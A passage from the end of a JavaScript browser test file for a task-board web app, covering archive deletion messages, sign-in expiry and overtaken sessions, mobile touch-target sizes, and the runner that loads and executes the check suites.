    await page.until("each part is told", `${SAID} === "1 ask deleted. Not deleted, because reopened since: Title three. Not deleted: Title two, Title one. Try again."`);
    assert.equal(parts, 2);
    return page;
  },

  async "the tab's title names a new sign-in and the archive together"() {
    const page = await showArchive(["one"]);
    await enter();
    await page.until("the notice is there", NEWS);
    assert.equal(await page.get("document.title"), "New sign-in · Archive · Board");
    await pick(page, "one");
    assert.equal(await page.get("document.title"), "New sign-in · Archive · Board");
    await go(page, "");
    await page.until("the open asks show", `document.title === "New sign-in · Board"`);
    return page;
  },

  async "a sign-in that has ended takes the archive and its question along"() {
    const page = await showArchive(["one", "two"]);
    await press(page, "archive-all");
    await board("expire");
    await deletePicked(page);
    await page.until("the form shows", DOOR);
    await new Promise((done) => setTimeout(done, 300));
    assert.equal(await page.get(`${ASKED} + ${SAID}`), "", "it stands beside the form");
    assert.equal(await page.get(`document.getElementById("archive-view").offsetParent`), null);
    assert.equal(await page.get(`document.getElementById("archive-rows").textContent + document.getElementById("question").textContent.includes("Title")`), "false");
    assert.equal(await page.get("document.activeElement.id"), "key");
    await signIn(page, await board("key"));
    await page.until("the same view is back", `${ROWS}.length === 2 && ${TITLES}`);
    assert.equal(await page.get(STATE), "Select the asks to delete, or one to reopen.");
    return page;
  },

  async "a deletion that a newer sign-in overtakes says what the board did"() {
    const page = await showArchive(["one", "two"]);
    // As when another tab signs out and in again: this one shows no form.
    const signInAnew = async () => {
      const newer = JSON.stringify(await enter());
      await page.get(`localStorage.setItem("keelboard.sign-in", ${newer}); window.dispatchEvent(new StorageEvent("storage", { key: "keelboard.sign-in" }))`);
    };
    /** The page's sign-in has ended, and `act` is what finds out: a poll that came first would take the board away. */
    const overtaken = async (act) => {
      let goOn;
      const held = new Promise((done) => (goOn = done));
      await page.intercept(`${base}/api/board*`, () => held);
      await page.get("readAgain()");
      const own = await page.get("signIn");
      await page.get(`localStorage.setItem("keelboard.sign-in", ${JSON.stringify(await enter())})`);
      assert.equal((await send("sign-out", { everywhere: false }, own)).status, 204);
      await act();
      await page.until("the newer sign-in is used", `signIn !== ${JSON.stringify(own)}`);
      goOn(null);
    };
    await signInAnew();
    await page.until("the table is back", TITLES);
    await overtaken(async () => {
      await press(page, "archive-all");
      await deletePicked(page);
    });
    await page.until("it says so", `${SAID} === "Nothing was deleted. Try again." && ${ROWS}.length === 2`);
    // Switching to another app and back is no answer to it.
    await comeBack(page);
    await settled("three");
    await page.until("the board was read since", shows("Show 1 more"));
    assert.equal(await page.get(SAID), "Nothing was deleted. Try again.");
    // The same for a reopening.
    await overtaken(async () => {
      await pick(page, "one");
      await press(page, "archive-reopen");
      await yes(page);
    });
    await page.until("it says so", `${SAID} === "It was not reopened. Try again." && ${TITLES}`);

    const signedIn = await board("signed-in");
    for (const lost of [true, false]) {
      await page.intercept(`${base}/api/asks/delete`, async ({ postData }) => {
        const body = lost ? "" : await (await send("asks/delete", JSON.parse(postData), signedIn)).text();
        await signInAnew();
        return lost ? "lost" : { body };
      });
      await page.until("the table shows", TITLES);
      await press(page, "archive-all");
      await deletePicked(page);
      if (lost) await page.until("the board tells", `${SAID}.startsWith("Not deleted: ") && ${SAID}.endsWith("Try again.")`);
      else await page.until("they are gone", `${SAID}.endsWith("deleted.") && ${shows("Nothing here.")}`);
    }

    for (const id of ["four", "five"]) await settled(id);
    await comeBack(page);
    await page.until("the table shows", `${ROWS}.length === 2 && ${TITLES}`);
    let release;
    await page.intercept(`${base}/api/asks/delete`, () => new Promise((done) => (release = done)));
    await pick(page, "four");
    await deletePicked(page);
    await until("it is on its way", () => release);
    await page.press("Escape");
    assert((await page.get(ASKED)).includes("Deleting…"), "the question hides what is on its way");
    await signInAnew();
    await page.until("the table is back", `${TITLES} && !${ASKED}`);
    await pick(page, "five");
    await press(page, "archive-delete");
    release("lost");
    await new Promise((done) => setTimeout(done, 300));
    assert((await page.get(ASKED)).includes("Title five"), "the old reply answers the new question");
    return page;
  },

  async "everything can be pressed with a thumb"() {
    const page = await show(["one", "two"], { phone: true });
    await page.get(`${card("one")}.querySelector("input").click()`);
    await page.get(`${part("one", "remove")}.click()`);
    const small = `[...document.querySelectorAll("button, .option")]
      .filter((b) => b.offsetParent && b.offsetHeight < 44).map((b) => b.innerText)`;
    assert.deepEqual(await page.get(small), []);
    assert.equal(await page.get(`getComputedStyle(document.querySelector("textarea")).fontSize`), "16px", "iOS zooms in");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");

    for (const long of ["many words ".repeat(40).trim(), "w".repeat(400)]) {
      await push("two", { options: [{ key: "a", label: long }] });
      await sendAnswer("two", { choice: "a" });
      await page.until("the whole option shows", tagged("two", `Answered: ${long}`));
      // Below the open ask it has a line, and the ask itself has all of it.
      await open(page, "two");
      assert.equal(await page.get(`${listed("two")}.offsetHeight`), 44, "the answer makes the row higher");
      const cut = `[...${card("two")}.querySelectorAll("h2, .option, .option *")].some((n) => n.scrollWidth > n.clientWidth && n.clientWidth)`;
      assert.equal(await page.get(cut), false, "text is cut");
      assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    }
    // The longest title a push takes.
    await push("two", { title: `Title two ${"w".repeat(890)}` });
    await page.until("the long title shows", says("two", "w".repeat(890)));
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    return page;
  },
};

Object.assign(checks, templateChecks({ board, browser, push, openTab, fresh, card, thief, askOf, answerTo, sendAnswer, seconds, sendAll, size, NARROW, SEND }));

Object.assign(checks, mediaChecks({ board, browser, push, openTab, fresh, settled, go, seconds, size }));

Object.assign(checks, pictureChecks({ board, browser, push, openTab, fresh, seconds, size }));

Object.assign(checks, drawnChecks({ push, openTab, fresh, settled, size, card, go, tapAt, clipboard: CLIPBOARD }));

Object.assign(checks, layoutChecks({ board, browser, push, openTab, fresh, show, size, settled, comeBack, visit, prepare, sendAll, sendAnswer, answerTo, seconds, press, SEND, NARROW }));

Object.assign(checks, keyChecks({ browser, board, push, openTab, fresh, settled, seconds, size }));

Object.assign(checks, languageChecks({ browser, board, push, openTab, fresh, settled, sendAll, signIn, size }));

Object.assign(checks, roleChecks({ board, browser, push, openTab, fresh, settled, comeBack, visit, prepare, sendAll, sendAnswer, answerTo, signIn, size, seconds, pointAt, SEND }));

Object.assign(checks, projectChecks({ board, push, openTab, fresh, settled, prepare, sendAll, answerTo, seconds, pointAt, tapAt, comeBack, size, SEND, NOTE, away }));

Object.assign(checks, endedChecks({ board, push, openTab, fresh, prepare, sendAll, seconds, pointAt, tapAt, SEND, HEARD }));

Object.assign(checks, severalChecks({ board, browser, push, openTab, fresh, answerTo, sendAll, sendAnswer, seconds, away, SEND, NOTE }));

Object.assign(checks, sittingChecks({ board, browser, push, openTab, fresh, prepare, sendAll, sendAnswer, answerTo, seconds, away, press, size, comeBack, visit, SEND }));

Object.assign(checks, calmChecks({ board, push, openTab, fresh, settled, sendAll, sendAnswer, seconds, away, visit, size, comeBack }));

Object.assign(checks, proposalChecks({ board, browser, push, openTab, fresh, answerTo, sendAll, seconds, SEND }));

Object.assign(checks, loadingChecks({ board, openTab, fresh, seconds }));

Object.assign(checks, homeChecks({ board, browser, push, fresh, card, text, thief, answerTo, seconds, press, sendAll }));

Object.assign(checks, explainChecks({ board, push, openTab, fresh, answerTo, sendAll, seconds, away, size, press, SEND, HEARD }));

Object.assign(checks, removeChecks({ board, push, openTab, fresh, settled, sendAnswer, size, seconds, pointAt, HEARD }));

Object.assign(checks, lowerChecks({ board, push, openTab, fresh, sendAnswer, seconds, size, pointAt, tapAt }));

Object.assign(checks, sessionChecks({ browser, board, push, fresh, seconds, size }));

Object.assign(checks, waitsChecks({ browser, board, push, fresh, seconds, size, pointAt }));

Object.assign(checks, wayChecks({ browser, board, push, openTab, fresh, settled, sendAnswer, seconds, size, tap }));

Object.assign(checks, wakeChecks({ browser, push, fresh, sendAll, seconds, size }));

const files = readdirSync(new URL(".", import.meta.url)).filter((name) => name.endsWith(".mjs"));
const sources = files.map((name) => readFileSync(new URL(name, import.meta.url), "utf8")).join("");
for (const name of files) assert(name === "check.mjs" || sources.includes(` from "./${name}";`), `nothing loads tests/page/${name}`);

/** Only some, while working on them (docs/develop.md). */
const chosen = Object.entries(checks).filter(([name]) => name.includes(process.env.PAGE_CHECK ?? ""));
assert(chosen.length, "PAGE_CHECK names no check");

try {
  let done = 0;
  // The number of a check that no other run has taken.
  for (let next; (next = chosen[await board("next")]); done++) {
    const [name, check] = next;
    running = { name, since: process.uptime() };
    const page = await check();
    for (const { url } of page.requests) assert(url.startsWith(base), `it loaded ${url}`);
    await page.close();
    console.log(`ok: ${name}`);
    running = null;
  }
  await browser.stop();
  console.log(`${done} of ${chosen.length} checks in ${Math.round(process.uptime())} s`);
  process.exit(0);
} catch (cause) {
  console.error(cause);
  process.exit(1);
}
